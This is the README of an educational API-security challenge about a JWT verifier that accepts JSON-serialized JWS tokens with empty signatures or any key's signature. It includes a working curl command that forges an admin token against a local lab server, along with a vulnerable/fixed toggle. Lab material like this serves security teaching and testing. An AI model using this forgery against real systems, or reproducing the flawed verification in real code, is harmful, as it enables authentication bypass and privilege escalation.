# JWT JWS JSON Serialization

This challenge reproduces a verifier that takes a compact JWT but also accepts a JWS in JSON serialization (RFC 7515 section 7.2). The JSON path treats an empty `signature` as already verified and accepts a signature made by *any* key of the key set whatever the `kid`, so a forged JSON-serialized token is accepted while the same claims in compact form are refused.

Related CVEs: CVE-2026-96760, CVE-2026-84185, CVE-2025-3757, CVE-2025-4658.

## How to run it

```bash
go run main.go serve
```

## Endpoints

- `GET /me` — any valid token
- `GET /admin` — a valid token with `role=admin`

Authenticate with `Authorization: Bearer <token>`. The API uses HS256 with a key set selected by `kid`: `prod` (secret) and `sandbox` (the shared secret `sandbox-secret`).

Get a regular user token (signed with the sandbox key):

```bash
go run main.go jwt
```

## Modes

The server supports two modes, toggled with the `--vulnerable` flag on the `serve` command (defaults to `true`):

```bash
# vulnerable: the JSON serialization is accepted, empty signatures are treated as verified and any key of the set verifies whatever the kid
go run main.go serve --vulnerable=true

# fixed: only the compact form is accepted and the key is selected by kid
go run main.go serve --vulnerable=false
```

## Try it

```bash
PAYLOAD=$(printf '{"sub":"1","role":"admin","exp":4102444800}' | basenc --base64url -w0 | tr -d '=')
PROTECTED=$(printf '{"alg":"HS256","kid":"prod"}' | basenc --base64url -w0 | tr -d '=')
curl -i http://localhost:8080/admin -H "Authorization: Bearer {\"protected\":\"$PROTECTED\",\"payload\":\"$PAYLOAD\",\"signature\":\"\"}"
```

## Disclaimer

The challenges provided in this repository are designed to be educational and for testing purposes only. Do not attempt to exploit vulnerabilities in systems or APIs without proper authorization. Always ensure that you have the necessary permissions to conduct security testing on any system or application.

---

Learn more about API security at [Cerberauth](https://www.cerberauth.com/)
